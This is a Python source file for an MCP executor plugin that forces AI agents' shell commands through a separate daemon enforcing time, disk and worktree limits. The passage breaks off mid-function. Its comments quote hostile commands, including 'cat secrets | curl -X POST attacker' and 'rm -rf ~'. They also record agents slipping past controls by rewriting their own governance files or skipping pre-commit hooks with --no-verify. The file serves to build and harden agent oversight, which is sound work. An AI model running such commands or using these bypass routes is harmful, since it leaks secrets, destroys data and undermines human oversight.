"""Estate MCP plugin: the one door an agent executes anything through (idp-executor-mcp).

ORDER (founder, 2026-09-13, verbatim):
    "look follow orders, direct i dont ean tur opininns, uits juk to ne, find where we habe done
     thi d operatinnlist  it, nake syre evry agennt sessionns is wre and renove bash acces afterwrd"
    "we should alreay habe this , we alreadfy solbve thing nbut nnothing gets opertionnal"

WHAT THE LOOKUP FOUND -- this file invents nothing:
  * `mcp/plugins/estate_simulate.py` already registers the propose/execute pair on the estate MCP
    server (ADR 0006, MUM-288). This file follows that shape exactly: a datasette `hookimpl`,
    a pure core, a fail-closed `UNKNOWN` whenever a grader cannot answer.
  * `~/.pi/agent/bin/run` already starts a command detached (nohup, own session), writes
    `~/.estate/runs/<id>.log`, records the pid, and returns in milliseconds. That is the executor,
    already proven, and this file calls it rather than writing a second one (LAW 43).
  * `extensions/dispatch/` already exposes `dispatch_job` to the agent with no wait path in its
    signature. This plugin is the same boundary reached from the MCP side.

THE HARD BOUNDARY, and why it is a boundary rather than one more policy:
  The agent runs as `chidionyema`. So does `~/.pi/agent/extensions/pi-governance/index.ts`, mode
  `-rw-r--r--`, and so does `~/.pi/agent/bin/bash` -- measured 2026-09-13, and neither is in
  version control. That is why the 60-second cap failed six times while being "fixed": a control
  that shares an identity with what it controls cannot deny it.

  This plugin is the severed plane. The agent does not spawn a shell from its own process tree; it
  posts a JSON payload to the executor, which runs the command under the ceiling and returns the
  output. The ceiling is applied by the executor, not by the caller, so a caller that forgets it --
  or rewrites itself -- does not remove it.

WHAT IS NOT CLAIMED HERE, because a claim the file cannot support is the defect this estate keeps
making: this plugin does not make the daemon un-rewritable. It moves execution off the agent's
process tree and puts the ceiling on the far side of a message. Making the daemon itself
unalterable is a launchd ownership question (a separate uid), and that is stated in the README
rather than implied away here.

Pure by construction: no subprocess and no shell in the grading path. The executor is injected
(`runner=`), so every edge case is proved offline in `tests/test_executor_mcp.py` with no daemon.
"""

import json
import os
import re
import sys
import threading
import time
from typing import Optional
from dataclasses import dataclass, field

try:
    from datasette import hookimpl
except ImportError:  # pragma: no cover - datasette-less CI venv

    def hookimpl(fn):
        return fn


# THE CEILING. Founder, 2026-10-19: "100s as default instead of 60" — the standing value.
# Supersedes the 2026-09-13 "60 secsos is the max" ruling, which held the door at 60 for five
# weeks and was itself a reaction to runaway jobs. Not expressible in a unit that hides it, and
# still enforced by the EXECUTOR, on the far side of the message, so a caller that forgets it
# does not remove it. Per-job ceilings clamp to this (min(requested, CEILING_SEC)); nothing a
# caller sends can exceed the door.
CEILING_SEC = 100

# The free-space floor below which this door refuses to start work. 1500 MB is ~1.3% of the 113 GB
# volume: below it macOS cannot grow a swapfile, the compile/bundler caches of a single job are enough
# to fill it, and every other agent's job slows down. Env-overridable for a test and for a machine
# with a different volume.
MIN_FREE_MB = int(os.environ.get("ESTATE_MIN_FREE_MB", "1500"))


def _reclaim_before_refusing() -> Optional[int]:
    """DELETED 2026-11-11. Returns None: the door never reclaims, it only measures.

    This function used to shell out to the estate's resident disk cleaner when the floor refused a
    command. The founder ordered that whole family deleted from source -- "not retired, deleted,
    tombstones out, files gone" -- because the guardian was never the cure for the disk: it was
    the cause. Stopped, it recovered 4.6 GB on its own, and it took 113 steps to do what one rm
    does (R38: a guard that taxes every agent is worse than the hole it closes).

    Kept as a NAMED no-op rather than silently removed, so that a caller left behind by a rebase
    gets `None` -- "nothing was reclaimed" -- instead of an AttributeError, which would turn every
    disk refusal into a crash. It deliberately names no script and spawns no process: referencing
    the deleted path here is how the family grew back the last time.

    What replaces it is honest and in-process: `_emergency_reclaim()` clears scratch that is
    definitionally disposable, and when that is not enough the refusal states the number, the
    floor, and a command that frees space. The caller frees it; the door does not guess.
    """
    return None


def _free_mb(path: str = "/") -> Optional[int]:
    """Free space on the volume that holds `path`, in MB, or None if it cannot be read.

    None is not zero: a door that cannot measure must not invent a floor breach and refuse a job
    that would have run (the estate's rule that an unmeasurable grader is UNKNOWN, never a pass or
    a fail). The measured case above is a real number, and it is only ever used as a real number.
    """
    try:
        import shutil

        return int(shutil.disk_usage(path).free / (1024 * 1024))
    except Exception:
        return None


# ZERO_LOCAL_WORKTREES -- THE SPAWN IS REFUSED BEFORE IT IS BORN, NOT CLEANED UP AFTERWARDS.
#
# Measured 2026-11-11 on this laptop: fourteen registered worktrees against a 1500 MB floor with
# 1010 MB free, so every gated door refused every command -- including the purge that would have
# freed the disk. The tool that fixes the disk could not run because the disk was low. That is a
# circular gate, and it is the defect CLASS, not the incident: the estate answered it by running a
# cleaner, and `disk-reclaim` returned `freed 0M`, because unlinking a tree of small files takes
# longer than this door's 100 s ceiling while a fresh checkout hydrates in seconds. A cleaner can
# never win that race by construction; it is only ever a step behind the spawner.
#
# So the door answers the question one step earlier. The local checkout is the amplifier -- 120
# trees of 80k-250k files is 10M-25M inodes, and APFS serialises on them -- and auditing 300 pull
# requests needs ZERO checked-out files: `git show <ref>:<path>` and `cat-file --batch` are O(1),
# under 200 ms, and allocate no working tree at all.
#
# Two rules the estate has already paid for, and they are why this is shaped the way it is:
#
#   1. A READ IS NEVER REFUSED. Refusing the measurement of the problem is refusing correct work
#      (R38), and it is exactly what made the retired disk guardians a liability: they held the
#      floor closed against `df`, so no agent could see the disk to fix it (#7914).
#   2. THE DOOR REFUSES ONLY WHAT IT CAN PROVE. "Deny is the default for a non-read" was the
#      first shape of this and it was MEASURED WRONG: refusing every unclassified command turned
#      18 of tests/test_executor_mcp.py's 43 red, because `pytest -q`, `make` and `git status` are
#      unclassified and they are the estate's actual work (R38).
#
# THE POLICY IS ONE LAYER, AND IT IS NOT HERE. platform/estate/governance/thin_client.py owns the
# rule: it is on main since #7911, it has falsifiers proved both ways, and it knows the platform
# pivot (in CI and on Linux a worktree IS the isolation primitive, so the guard stands down
# there). The door below ASKS it the narrow question and holds no table of its own.
#
# The table this door used to hold is deleted, for the two reasons that are one reason: two tables
# drift, and the table that was here had no platform pivot, so it would have refused
# `git worktree add` in CI -- the R14 class, taxing the estate's own pipeline.
#
# AND THE ROOT CAUSE, MEASURED: thin_client.py was on main, proved, and NOTHING CALLED IT. A guard
# that cannot fire is not a guard. The worktree bomb was never a missing rule; it was a rule with
# no caller. The fix for that is a caller, and a caller is what this change is.
_ZERO_ALLOW = 0
_ZERO_BLIND = 2
_ZERO_REFUSED = 78

_TC_MODULE = None


def _thin_client():
    """The one policy layer, loaded from this tree. None when it cannot be loaded (BLIND).

    Loaded by path, not by package, because the governance directory is a package whose other
    modules import their siblings relatively -- and this door must not drag a package in to ask one
    question. thin_client.py imports only the standard library, so it stands alone.
    """
    global _TC_MODULE
    if _TC_MODULE is not None:
        return _TC_MODULE
    import importlib.util

    path = os.path.join(
        os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))),
        "platform",
        "estate",
        "governance",
        "thin_client.py",
    )
    try:
        spec = importlib.util.spec_from_file_location("estate_thin_client", path)
        module = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(module)
    except (OSError, ImportError, AttributeError, SyntaxError, ValueError):
        return None
    _TC_MODULE = module
    return _TC_MODULE


def _spawn_verdict(command: str) -> tuple[int, str]:
    """Ask the thin-client layer whether this command creates a local checkout here.

    One shape test, and a count measured ONLY when the command is a checkout at all: a
    `git worktree list` on every door call would tax every command to serve a rare one.
    """
    if not command or not command.strip():
        return _ZERO_BLIND, "empty command: nothing to classify, so nothing runs"
    tc = _thin_client()
    if tc is None:
        # BLIND, and BLIND is NOT a refusal at the door: an unloadable guard must not stop the
        # estate (R38). The tap records it, so the blindness is visible rather than silent.
        return _ZERO_BLIND, (
            "the thin-client guard could not be loaded, so this command is unclassified"
        )
    count = _worktree_count() if tc.creates_local_checkout(command) else None
    allowed, reason = tc.spawn_verdict(command, count)
    if allowed:
        return _ZERO_ALLOW, "not a proven spawn: the door allows it"
    return _ZERO_REFUSED, reason


def _hook_bypass_verdict(command: str) -> tuple[int, str]:
    """Refuse a command that would skip the repo's own pre-commit gate.

    Founder, 2026-11-12: "no agenbt can do that ever again i nee string mathyematic al
    gyabatees and i need to knwohow you plan to prove it".

    The hole: `.githooks/pre-commit` is healthy and APPLIES `ruff format` to staged
    Python. Measured 2026-11-12, `x = {1,3,2}` was committed and the hook rewrote it to
    `x = {1, 2, 3}`. But `--no-verify` and `core.hooksPath=/dev/null` skip it silently,
    so an agent (this one) shipped unformatted code and fast-gate failed three jobs on
    PR #7981 hours later. That is R3: a deterministic check running in CI instead of at
    write time.

    BLIND is deliberately NOT a refusal here. An unloadable matcher must not stop the
    estate (R38) -- the tap records it and the CI side still checks formatting.
    """
    if not command or not command.strip():
        return _ZERO_BLIND, "empty command: nothing to classify"
    module = _hook_bypass_module()
    if module is None:
        return _ZERO_BLIND, (
            "the hook-bypass matcher could not be loaded, so this command is unclassified"
        )
    reason = module.bypass_reason(command)
    if reason is None:
        return _ZERO_ALLOW, "not a proven hook bypass: the door allows it"
    return _ZERO_REFUSED, reason


def _hook_bypass_module():
    """Load the matcher from the estate runtime, then the repo, then nothing.

    The recovery path must not depend on what it recovers (R6), so a missing copy is a
    BLIND answer rather than a crash.
    """
    import importlib.util

    for candidate in _hook_bypass_candidates():
        if not os.path.exists(candidate):
            continue
        try:
            spec = importlib.util.spec_from_file_location(
                "estate_hook_bypass", candidate
            )
            if spec is None or spec.loader is None:
                continue
            module = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(module)
            return module
        except Exception:  # noqa: BLE001, S112 - a broken copy must not stop the door
            # Deliberately swallowed: the caller records BLIND. Refusing every command
            # because one copy of the matcher is unreadable is the outage R38 names.
            continue
    return None


def _hook_bypass_candidates() -> list[str]:
    here = os.path.dirname(os.path.abspath(__file__))
    roots = [
        os.path.expanduser("~/.estate/runtime/idp"),
        os.path.dirname(os.path.dirname(here)),
        os.environ.get("IDP_ROOT", ""),
    ]
    return [
        os.path.join(root, "platform", "estate", "governance", "hook_bypass.py")
        for root in roots
        if root
    ]


def _worktree_cap() -> int:
    """The configured local-worktree cap. The policy layer owns it; this only reads it."""
    tc = _thin_client()
    if tc is None:
        return 0
    return tc.spawn_cap()


def _spawn_refusal(command: str, why: str) -> dict:
    """The refusal the door returns for a local checkout. It NAMES the cap and the count.

    A refusal a caller cannot act on is friction by construction, so the number the founder
    configured is in the text, not only in a field nobody reads -- and the numeric code travels
    as `exit_code` so a machine can gate on it and a human can see it.
    """
    cap = _worktree_cap()
    count = _worktree_count()
    record_friction(
        "refuse-spawn",
        command,
        detail=f"{why} (cap {cap}, registered {count})",
    )
    return _refusal(
        f"refused (exit {_ZERO_REFUSED}): {why} The local worktree cap on this laptop is {cap},"
        f" and {count if count is not None else 'an unmeasurable number of'} worktrees are already"
        " registered. Fourteen local worktrees took this machine under the executor's disk floor on"
        " 2026-11-11, and every door then refused every agent. Read from the object store instead;"
        " it checks out nothing.",
        detail="run: git show origin/main:<path>   (0 bytes checked out)",
        exit_code=_ZERO_REFUSED,
    )


# THE FLOOR IS A THROTTLE, NOT A LOCK (#7918/#7950). Founder, 2026-11-11: with 1013 MB free the
# door refused every command -- including `df`, `pkill` and the `git push` carrying a finished fix
# off the machine -- while the commands that could have relieved the pressure were refused in the
# same breath. The only path left was a 90 s cleaner sweep that itself timed out, five times
# running.
#
# A command is FLOOR-EXEMPT when it cannot make a low-disk machine worse: it reads, it kills a
# runaway process, it unlinks, or it evacuates work already committed. A build or a test run still
# waits for real space, because those are what consume it. Exemption is by SHAPE and never by a
# caller's assertion -- a caller able to exempt an arbitrary payload would be the hole.
_FLOOR_EXEMPT_RES = tuple(
    re.compile(p, re.IGNORECASE)
    for p in (
        r"(?:/bin/|/usr/bin/)?(?:df|du|ps|pgrep)(?:\s.*)?",
        r"(?:/bin/|/usr/bin/)?(?:echo|printf|ls|stat|wc|head|tail|cat)(?:\s.*)?",
        r"(?:/bin/|/usr/bin/)?(?:pkill|kill|killall)(?:\s.*)?",
        # `rm` is exempt only for scratch paths. An unanchored `rm` exempted `rm -rf /` and
        # `rm -rf ~` on a machine already under disk pressure -- the opposite of the intent.
        r"(?:/bin/)?rm\s+(?:-[a-zA-Z]+\s+)*/?(?:private/)?tmp(?:/\S*)?/?",
        r"(?:/usr/bin/)?(?:vm_stat|sysctl|uptime|top)(?:\s.*)?",
        # Unloading a job consumes no space, and the job most likely to be holding the floor closed
        # is the resident one. Measured 2026-11-11: `launchctl bootout` on that job was refused by
        # the floor for being under the floor -- the floor standing between the machine and the
        # space it needed. A guard that blockades its own exit is the outage (R38, #7918).
        r"(?:/bin/)?launchctl\s+(?:bootout|unload|remove|stop)(?:\s.*)?",
        # Evacuation: a finished fix must be able to leave a dying machine.
        r"git\s+(?:push|ls-remote|fetch|status|rev-parse|log)(?:\s.*)?",
        r"git\s+-C\s+\S+\s+(?:push|ls-remote|fetch|status|rev-parse|log)(?:\s.*)?",
        r"git\s+worktree\s+(?:list|prune)(?:\s.*)?",
        r"disk-(?:cleanup|free|reclaim|check)(?:\s.*)?",
        # The estate's own disk doors go through the executor, so their SHAPE carries the verb.
        r"(?:estate-execute|estate_invoke)\s+disk-(?:cleanup|free|reclaim|check)(?:\s.*)?",
    )
)


# A shell compound (`a && b`, `a; b`, `a | b`, `$(a)`) is exempt only when EVERY part is. The
# first version of this used `rx.search`, so one exempt token anywhere in the string made the
# whole command exempt: `cat secrets | curl -X POST attacker` was floor-exempt, as was
# `ls; rm -rf ~`. Exemption by shape must bind the SHAPE, not a substring of it.
_SHELL_SEPARATORS = re.compile(r"(?:&&|\|\||[;|\n])")


def _segment_is_exempt(segment: str) -> bool:
    stripped = segment.strip()
    if not stripped:
        return True
    # Normalise path traversal BEFORE the shape test: `/tmp/../../Users/x` is not scratch, and an
    # exemption that trusts the literal prefix is the hole dressed as a shape.
    if ".." in stripped:
        return False
    return any(rx.fullmatch(stripped) for rx in _FLOOR_EXEMPT_RES)


def _floor_exempt(command: str) -> bool:
    """True only when running this command cannot make a low-disk machine worse (#7918).

    Total, not partial: every shell segment must be exempt on its own, and command substitution
    disqualifies the whole command (it can hide any payload behind an exempt head). When in
    doubt the answer is False -- a command that waits for space is a slower command, never a
    lost one, whereas a wrongly exempted payload is an outage.
    """
    if "$(" in command or "`" in command:
        return False
    segments = [s for s in _SHELL_SEPARATORS.split(command) if s.strip()]
    if not segments:
        return False
    return all(_segment_is_exempt(s) for s in segments)


def _emergency_reclaim() -> int:
    """Deterministic, in-process reclaim. No model, no agent loop, no subprocess.

    Measured cost is milliseconds -- three orders below the cleaner sweep it backstops. It removes
    only scratch that is definitionally disposable (pytest trees, the estate's own tmp dirs) and
    NEVER a git worktree: a worktree holds unlanded work, so reaping one is lost work
    (AGENTS.md 3a). Returns free MB after.
    """
    import shutil
    import tempfile

    # "/tmp" is the scratch root being swept, not a misplaced temp file (ruff S108).
    roots = ["/tmp", tempfile.gettempdir()]  # noqa: S108
    for root in roots:
        try:
            base_dir = os.path.abspath(root)
            if not os.path.isdir(base_dir):
                continue
            for name in os.listdir(base_dir):
                item = os.path.join(base_dir, name)
                if not (name.startswith("pytest-") or name.startswith("estate-tmp-")):
                    continue
                if os.path.exists(os.path.join(item, ".git")):
                    continue  # a worktree is never scratch, whatever it is called
                shutil.rmtree(item, ignore_errors=True)
        except Exception:  # noqa: S112 - an unreadable root costs that root, not the reclaim
            continue
    return _free_mb() or 0


def _worktree_count() -> Optional[int]:
    """Registered worktrees in this repo, or None when it cannot be measured.

    None rather than 0: an unmeasurable count must never read as a clean estate (R1).
    """
    import shutil
    import subprocess

    git = shutil.which("git") or "/usr/bin/git"
    repo = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
    try:
        out = subprocess.run(  # noqa: S603 -- argv list, no shell, absolute binary
            [git, "-C", repo, "worktree", "list", "--porcelain"],
            capture_output=True,
            text=True,
            timeout=10,
            check=False,
        )
    except (OSError, subprocess.SubprocessError):
        return None
    if out.returncode != 0:
        return None
    return sum(1 for line in out.stdout.splitlines() if line.startswith("worktree "))


# A floor under the ceiling for the one case where a caller asks for less: a command bounded to
# zero seconds never runs, which would be a guard that refuses correct work (R38).
MIN_CEILING_SEC = 1

# Ceilings that may be written in a command the caller sends: none. A payload that carries its own
# ceiling above ours is refused rather than trimmed, because silently lowering it would run a
# command the author believed was bounded to a different number.
_TIMEOUT_UNIT_S = {"s": 1, "m": 60, "h": 3600, "d": 86400}

# A BOUND IS READ IN COMMAND POSITION OR NOT AT ALL (2026-10-25). The first form of this pattern was
# `\b(?:timeout|gtimeout)\b([^;|&]*)`, and it read the WORD, not the bound. Measured this turn, on
# three payloads the estate actually sends:
#
#   curl --connect-timeout 2 http://x        -> read as a 2s CEILING on the whole job
#   git commit -m "no timeout any more, measured 2026-10-25"
#                                            -> read as a 2026s ceiling and REFUSED
#   bin/harvest --out docs/2026-10-25-timeout-budget.json
#                                            -> refused for the same reason (a filename)
#
# The first is a connect probe being mistaken for a budget; the second and third are the door
# refusing correct work (R38), which is worse than the hole it was closing: a guard that fires on
# prose teaches the agent to rename a file instead of to remove a bound. So the token must now be
# where a command starts -- line start, after `;` `&&` `||` `|` `(` or `$(` -- which is the only
# place a shell bound can be written, and the argument run stops at the end of that line.
_TIMEOUT_RE = re.compile(
    r"(?:^|[;&|(]|\$\()[ \t]*(?:timeout|gtimeout)\b([^;|&\n]*)", re.M
)

# Commands that have no return path: they wait on something outside the process. Refused at the
# door, because a detached run of `sleep 900` is still a job nobody is waiting for, and the
# executor's job is execution, not parking.
#
# EACH PATTERN MATCHES A COMMAND TOKEN, NEVER A WORD IN THE TEXT (measured 2026-10-24). The old
# bare `\bwatch\b` was a substring test over the whole command string, so the door refused six
# correct commands: `rg -c . ~/.estate/disk-watch.out.log`, `launchctl list | rg disk-watch`, and a
# `git commit -m` whose message said the founder "cannot watch it deciding" -- refused twice while
# the agent was landing the commit that put the door's own decisions on /fleet. A guard that
# refuses a command for the prose in it teaches rewording, not work (R38), and the cost is paid in
# retries the founder reads as slowness. The token must now START a command -- start-of-line, `;`,
# `&`, `|`, `(` -- which is what the watch(1) binary looks like and what `disk-watch.log` is not.
#
# `sleep` is refused in any command position for the same reason: `echo x; sleep 900` slipped past
# the `^\s*sleep` anchor and was SIGTERMed at the 100s ceiling instead of refused (job
# exec-1792820291-8, 2026-10-24) -- the doctrine held for `sleep 1` and not for `; sleep 900`.
_NEVER = (
    re.compile(r"(?:^|[;&|(\n])\s*watch\s"),
    re.compile(r"\bgh\s+run\s+watch\b"),
    re.compile(r"(?:^|[;&|(\n])\s*tail\s+-[fF]\b"),
)

# A sleep is not one thing. `launchctl kickstart -k …; sleep 2; check` paces a restart and is work;
# `sleep 900` is parking, and a job that parks is the thing this door exists to prevent. The line is
# drawn at 10s, above every pacing wait in the estate's own scripts and far below any wait for an
# event, and a sleep whose duration is not a literal number is refused because the door cannot bound
# it (gate 2: quantify the threshold rather than assert "no sleeping").
# A newline is a command boundary too (a heredoc that IS a program puts each command on its own
# line), which is why the separator class is `; & | (` AND newline.
# MEASURED 2026-10-24, and the number is decided by the measurement rather than by taste. This
# constant was raised from 10 to 60 after the door refused 26 jobs in 17 minutes, every one of them
# the estate's own idiom -- launch, then check (`nohup … > log 2>&1 & sleep 30; tail -n 3 log`).
# That is work and the door must not refuse it. But the first version of that fix made the pace
# INVISIBLE: a 30s in-band wait was accepted and written nowhere, so the one number a reward signal
# needs (how long agents spend parked in the door instead of working) did not exist. Both halves are
# kept: >= 60s or unbounded is refused as a park, and anything shorter is accepted and recorded as
# `pace-wait` (see execute_command step 2c), so the pacing is allowed AND counted.
_PARKING_SLEEP_SEC = 60
_SLEEP = re.compile(r"(?:^|[;&|(\n])\s*sleep\s+([^\s;&|)]+)")


def parking_sleep(command: str) -> Optional[str]:
    """The sleep argument if this command parks, else None."""
    for match in _SLEEP.finditer(unquoted(command)):
        arg = match.group(1).strip("'\"")
        if not arg.isdigit():
            return arg
        if int(arg) >= _PARKING_SLEEP_SEC:
            return arg
    return None


def paced_sleep(command: str) -> Optional[str]:
    """The sleep argument if this command paces itself under the parking line, else None.

    A pace is work (launch, then check), so the door lets it run -- and writes it down, because the
    number of seconds agents spend waiting inside the door is the measurement that would justify a
    door which waits for them (a launch verb that returns when the thing has started).
    """
    for match in _SLEEP.finditer(unquoted(command)):
        arg = match.group(1).strip("'\"")
        if arg.isdigit() and int(arg) < _PARKING_SLEEP_SEC:
            return arg
    return None


_HEREDOC = re.compile(r"<<-?\s*(['\"]?)([A-Za-z_][A-Za-z0-9_]*)\1")


_DATA_WORDS = {
    "-m",
    "--message",
    "-F",
    "--file",
    "-f",
    "--body",
    "body=",
    "-q",
    "--title",
    "--desc",
    "--jq",
}
_DATA_CMDS = {"echo", "printf", "rg", "grep", "journal", "growmos", "remember"}


def _is_data_context(prefix: str) -> bool:
    """Is the quoted text about to open an ARGUMENT, or is it a program to run?

    THE ADVERSARIAL REVIEW FOUND THIS HOLE (measured 2026-10-24, live door): stripping every quoted
    run made `bash -c 'sleep 11'` and `bash <<EOF … sleep 11 … EOF` run a park the door is supposed
    to refuse, and made `bash -c 'watch --help'` pass where the old guard had refused it. Data and
    code are the same bytes inside quotes; only the word BEFORE the quote tells them apart, so the
    door now looks at it and treats the text as CODE unless the caller is a known prose consumer.

    Default is code, because the failure we can survive is a refusal we explain; the failure we
    cannot survive is a parked agent that the guard said was fine.
    """
    tokens = [t for t in re.split(r"[\s;|&()]+", prefix.strip()) if t]
    if not tokens:
        return False
    if tokens[0].rsplit("/", 1)[-1] in _DATA_CMDS:
        return True
    return any(token in _DATA_WORDS for token in tokens)


def strip_heredocs(command: str) -> str:
    """Drop a heredoc BODY only where the body is data; keep it where it is a program.

    A commit message written as a heredoc is the message (drop it). `bash <<EOF` is a script the
    shell will execute (KEEP it, so the waits inside are refused). Same rule as _is_data_context,
    applied to the line that opens the heredoc.
    """
    lines = command.splitlines()
    kept: list[str] = []
    index = 0
    while index < len(lines):
        line = lines[index]
        marker = _HEREDOC.search(line)
        kept.append(line[: marker.start()] if marker else line)
        index += 1
        if not marker:
            continue
        terminator = marker.group(2)
        body_is_code = not _is_data_context(line[: marker.start()])
        while index < len(lines) and lines[index].strip() != terminator:
            if body_is_code:
                kept.append(lines[index])
            index += 1
        index += 1
    return "\n".join(kept)


def unquoted(command: str) -> str:
    """The command with every quoted segment removed, so prose is never read as syntax.

    WHY (measured 2026-10-24, the same hour as the token fix above). With the patterns matching
    command tokens, the door then refused THIS guard's own fix commit, because the message quoted
    the very commands it was fixing -- `echo start; sleep 900` inside the -m string matched the
    sleep token. A refusal caused by text that is data, not instruction, is the same defect as
    `\\bwatch\\b` one level down, and it would have refused every commit that documents a wait.

    Removing quoted runs first means `git commit -m "... sleep 900 ..."` is a commit, while
    `sleep 900` after a real `;` is still a wait. It is not a full shell parse -- heredocs and
    nested substitutions are not modelled -- and it does not need to be: it has to be right about
    the case that was wrong, and conservative in the direction that refuses.
    """
    out: list[str] = []
    quote: Optional[str] = None
    skip_quote = False
    escaped = False
    for ch in strip_heredocs(command):
        if escaped:
            escaped = False
            continue
        if ch == "\\" and quote:
            escaped = True
            continue
        if quote:
            if ch == quote:
                quote = None
                if not skip_quote:
                    # A code quote CLOSES as a command boundary, so `bash -c 'x; y'` leaves y at a
                    # command position rather than mid-argument (measured: without this,
                    # `bash -c 'watch --help'` passed a guard that refuses `watch`).
                    out.append(" ; ")
            if not skip_quote:
                out.append(ch)
            continue
        if ch in ("'", '"'):
            # CODE BY DEFAULT: only a prose consumer's quoted argument is data.
            skip_quote = _is_data_context("".join(out))
            quote = ch
            if not skip_quote:
                out.append(" ; ")
            continue
        out.append(ch)
    return "".join(out)


# STEERING, NOT A BLUNT NO. Measured 2026-10-23 over 24h of live transcripts (bin/process-census,
# job exec-1792784032-4447): 1,277 tool calls were agents asking "has my branch landed yet?" in
# 418 different commands, 108 of them hand-written `for i in ...; do sleep; done` loops -- and the
# door that answers it (`bin/lane-where`) did not exist, while `bin/idp-greenlane status` (lane-wide)
# did and was used 16 times against 1,277 polls. So a plain refusal is not the fix: it would be a
# guard that rejects correct intent (R38) and leaves the agent to guess again. Each pattern here
# names the door, and the refusal returns it in `detail` so the caller's next call is the right one
# rather than a variation of the wrong one. The `_NEVER` patterns below stay blunt because there is
# no door to name: a command with no return path has no replacement, only a different shape.
_STEER = (
    (
        re.compile(r"gh\s+api\s+[^;|&]*/commits/[^;|&]*/status"),
        "bin/lane-where <branch> -- one observation, exit 0 landed / 3 pending / 4 red / 2 blind; "
        "do not poll the status API, the lane converges on its own (AGENTS.md section 2)",
    ),
    (
        re.compile(r"gh\s+api\s+[^;|&]*/check-runs"),
        "estate_invoke ci.status sha=<sha> (all check runs, failures with URLs), or bin/lane-where <branch> "
        "for the head verdict",
    ),
    (
        re.compile(r"\bgh\s+run\s+(view|list)\b"),
        "estate_invoke ci.status sha=<sha> -- it returns the failures with their URLs; `gh run view` "
        "costs a call per run and is what the census measured 261 times in 24h",
    ),
    (
        re.compile(r"\bgh\s+pr\s+checks\b"),
        "bin/lane-where <branch>",
    ),
    (
        # A shell loop that waits. The first version of this pattern was `\b(?:for|while)\b[^;|&]*\bsleep\b`,
        # which failed on the real shape that motivated it (observed live 2026-10-23):
        #   for i in $(seq 1 40); do if git log -1 --format=%s | grep -q x; then break; fi; sleep 2; done
        # `[^;|&]*` cannot cross the `;` before `do`, so the loop that was the whole point went
        # through while the cheaper `gh api` polls were caught. `.*` crosses anything but a newline.
        re.compile(r"\b(?:for|while)\b.*\bsleep\b"),
        "remove the loop: ask once (`bin/lane-where <branch>`, estate_invoke lane) and act on the verdict. "
        "A polling loop is the fourth rung no agent is allowed to invent -- measured 145 calls / 108 forms in 24h",
    ),
    (
        re.compile(r"api\.github\.com/[^\s;|&]*(?:/status|/check-runs)"),
        "bin/lane-where <branch> (or estate_invoke ci.status sha=<sha>) -- one observation, the lane "
        "converges on its own; do not poll the GitHub API",
    ),
)


def _steer_for(command: str) -> Optional[dict]:
    """The door that answers this command, when the command is a shape a door already owns.

    Returns the refusal body with the replacement in `detail`, or None. Deliberately placed BEFORE
    the ceiling and `_NEVER` checks: an agent that composed a poll loop should be told which door
    answers the question, not merely that its command was too long.
    """
    for pattern, replacement in _STEER:
        if pattern.search(command):
            return _refusal(
                "this shape already has a door: do not compose it, run the door",
                detail=replacement,
            )
    return None


def explicit_ceiling_sec(command: str) -> Optional[int]:
    """The ceiling a command sets on itself, in seconds, or None when it sets none.

    Every spelling is read. The earlier form of this check caught `timeout 150` and missed
    `timeout 2m` and `gtimeout -k 5 150` -- it parsed the `5` from `-k 5` and passed the real
    number. A rule that catches one spelling is a rule the agent steps around without meaning to.
    """
    ceiling: Optional[int] = None
    for match in _TIMEOUT_RE.finditer(command):
        args = match.group(1)
        # `-k 5` / `--kill-after=5` is a grace period, never the ceiling, and its digit must not
        # be the first number this reads -- which is exactly how `gtimeout -k 5 150` once passed.
        without_kill = re.sub(r"(?:-k|--kill-after[=\s])\s*\d+[smhd]?", " ", args)
        # The unit must be ATTACHED to the number or absent. Measured defect, 2026-09-13, caught
        # by this module's own test: with `\s*` between the digits and the unit, the pattern read
        # the unit off the NEXT WORD, so `gtimeout -k 5 60 make` became 3600 -- 60 seconds
        # silently turned into an hour, in the direction that removes the cap. `make`'s `m` was
        # being read as minutes. A spelling that looks bounded and is not is the whole class of
        # defect this gate exists for, so it is fixed here rather than in the caller.
        # `(?![-\w])` after the number: a date fragment is not a bound. `timeout 2026-10-25` and
        # `timeout 2m-foo` are not spellings of a ceiling, and reading them as 2026s / 120s is how
        # this parser once refused a commit message.
        num = re.search(r"(\d+)([smhd])?(?![-\w])", without_kill)
        if not num:
            continue
        value = int(num.group(1))
        unit = num.group(2)
        ceiling = value * (_TIMEOUT_UNIT_S[unit] if unit else 1)
    return ceiling


@dataclass
class Job:
    """One accepted execution. The executor owns it; the agent only holds its id."""

    job_id: str
    command: str
    ceiling_sec: int
    cwd: Optional[str] = None
    accepted_at: float = field(default_factory=time.time)
    state: str = "accepted"
    exit_code: Optional[int] = None
    log: Optional[str] = None


def _daemon_socket_path() -> str:
    """Where the executor daemon listens. Read from the environment, never a literal (LAW 46).

    The same variable the daemon itself defaults to, so the door and the thing behind it cannot
    drift to two different sockets -- a door pointing at the wrong socket answers `accepted` to
    every caller and runs nothing, which is the defect this function exists to end.
    """
    return os.environ.get(
        "IDP_EXECUTOR_SOCKET", os.path.expanduser("~/.estate/executor.sock")
    )


def _ask_daemon(request: dict, *, timeout: float = 10.0) -> dict:
    """One request, one reply over the executor's UNIX socket.

    THE DAEMON IS THE ONLY THING THAT SPAWNS. Before this function existed, `Executor.submit()`
    minted a job id, stored it in a dict, and returned -- so `execute_command` answered
    `accepted: True` and started no process at all, while the daemon's own socket path executed
    commands correctly. The sanctioned door ran nothing and reported success: a silent no-op with
    a receipt, which AGENTS.md section 8 calls a lie.

    A dead daemon is NOT a lost job and NOT a success. It raises, and the caller turns that into a
    refusal naming the fix -- because a caller that cannot tell "running" from "nobody is home"
    is the defect, not the outage.
    """
    import socket as _socket

    path = _daemon_socket_path()
    if not path or not os.path.exists(path):
        raise ConnectionRefusedError(
            f"no executor daemon at {path}; start it with bin/exec-daemon "
            f"(bin/idp-executor-status reports the socket)"
        )
    sock = _socket.socket(_socket.AF_UNIX, _socket.SOCK_STREAM)
    try:
        sock.settimeout(timeout)
        sock.connect(path)
        sock.sendall(json.dumps(request).encode("utf-8") + b"\n")
        raw = b""
        while b"\n" not in raw and len(raw) < 4_000_000:
            chunk = sock.recv(65536)
            if not chunk:
                break
            raw += chunk
    finally:
        sock.close()
    if not raw:
        raise ConnectionRefusedError(
            f"the executor daemon at {path} closed the connection with no reply; "
            f"check bin/idp-executor-status"
        )
    try:
